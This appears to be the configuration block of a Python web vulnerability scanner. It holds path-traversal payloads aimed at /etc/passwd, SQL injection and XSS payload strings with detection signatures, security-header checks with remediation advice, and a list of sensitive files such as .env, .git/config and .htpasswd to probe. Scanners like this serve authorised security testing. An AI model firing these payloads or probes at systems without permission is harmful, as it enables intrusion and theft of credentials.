REQUEST_TIMEOUT  = 10      # seconds per request
REQUEST_DELAY    = 0.2     # seconds between requests (be polite)
MAX_CRAWL_DEPTH  = 2       # link-following depth
MAX_URLS         = 50      # cap on URLs to test
USER_AGENT       = 'Mozilla/5.0 (compatible; WebScanner/1.0; +for-authorized-testing)'

# LFI payloads — ordered from most to least detectable
LFI_PAYLOADS = [
    '../../../etc/passwd',
    '../../../../etc/passwd',
    '../../../../../etc/passwd',
    '../../../../../../etc/passwd',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '..%2f..%2f..%2fetc%2fpasswd',
    '/etc/passwd',
    'C:\\Windows\\System32\\drivers\\etc\\hosts',
    '..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts',
]

LFI_SIGNATURES = [
    'root:x:0:0',
    'root:*:0:0',
    '[boot loader]',
    '[extensions]',
    'for 16-bit app support',
]

# SQLi payloads
SQLI_PAYLOADS = ["'", '"', "' OR '1'='1", "' OR '1'='1'--", "1 AND 1=2"]

SQLI_ERRORS = [
    'you have an error in your sql syntax',
    'warning: mysql',
    'unclosed quotation mark',
    'quoted string not properly terminated',
    'pg_query()',
    'supplied argument is not a valid mysql',
    'ora-01756',
    'microsoft ole db provider for sql server',
    'odbc microsoft access driver',
    'sqlite3.operationalerror',
    'syntax error or access violation',
    'division by zero',
    'invalid query',
]

# XSS payloads
XSS_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '"><script>alert("XSS")</script>',
    "'><script>alert('XSS')</script>",
    '<img src=x onerror=alert("XSS")>',
    'javascript:alert("XSS")',
]

XSS_MARKER = 'alert("XSS")'

# Security headers that should be present
SECURITY_HEADERS = {
    'Strict-Transport-Security': {
        'severity': 'MEDIUM',
        'description': 'HSTS not set — allows HTTP downgrade attacks.',
        'remediation': 'Add: Strict-Transport-Security: max-age=31536000; includeSubDomains',
    },
    'Content-Security-Policy': {
        'severity': 'MEDIUM',
        'description': 'No CSP — increases XSS risk.',
        'remediation': 'Define a Content-Security-Policy header restricting script sources.',
    },
    'X-Frame-Options': {
        'severity': 'MEDIUM',
        'description': 'No X-Frame-Options — clickjacking possible.',
        'remediation': 'Add: X-Frame-Options: DENY or SAMEORIGIN',
    },
    'X-Content-Type-Options': {
        'severity': 'LOW',
        'description': 'No X-Content-Type-Options — MIME-sniffing attack possible.',
        'remediation': 'Add: X-Content-Type-Options: nosniff',
    },
    'Referrer-Policy': {
        'severity': 'LOW',
        'description': 'No Referrer-Policy — may leak URLs in Referer header.',
        'remediation': 'Add: Referrer-Policy: strict-origin-when-cross-origin',
    },
    'Permissions-Policy': {
        'severity': 'LOW',
        'description': 'No Permissions-Policy — browser features not restricted.',
        'remediation': 'Add: Permissions-Policy: geolocation=(), camera=(), microphone=()',
    },
}

# Sensitive files to probe
SENSITIVE_FILES = [
    ('.env',             'CRITICAL', 'Environment file — may contain credentials/API keys'),
    ('.git/HEAD',        'CRITICAL', 'Git repository exposed — source code readable'),
    ('.git/config',      'CRITICAL', 'Git config exposed'),
    ('config.php',       'HIGH',     'PHP config file exposed'),
    ('wp-config.php',    'HIGH',     'WordPress config file exposed'),
    ('config.yml',       'HIGH',     'YAML config exposed'),
    ('config.yaml',      'HIGH',     'YAML config exposed'),
    ('config.json',      'HIGH',     'JSON config exposed'),
    ('database.yml',     'HIGH',     'Database config exposed'),
    ('settings.py',      'HIGH',     'Django settings exposed'),
    ('.htpasswd',        'HIGH',     'Password file exposed'),
    ('backup.zip',       'HIGH',     'Backup archive exposed'),
    ('backup.tar.gz',    'HIGH',     'Backup archive exposed'),
    ('dump.sql',         'HIGH',     'SQL dump exposed'),
    ('db.sql',           'HIGH',     'SQL dump exposed'),
    ('phpinfo.php',      'MEDIUM',   'PHP info page exposed — reveals server config'),
    ('info.php',         'MEDIUM',   'PHP info page exposed'),
    ('test.php',         'MEDIUM',   'Test file exposed'),
    ('admin/',           'MEDIUM',   'Admin panel accessible'),
    ('robots.txt',       'INFO',     'robots.txt found — may reveal hidden paths'),
    ('sitemap.xml',      'INFO',     'Sitemap found'),
    ('crossdomain.xml',  'INFO',     'Flash crossdomain policy found'),
]
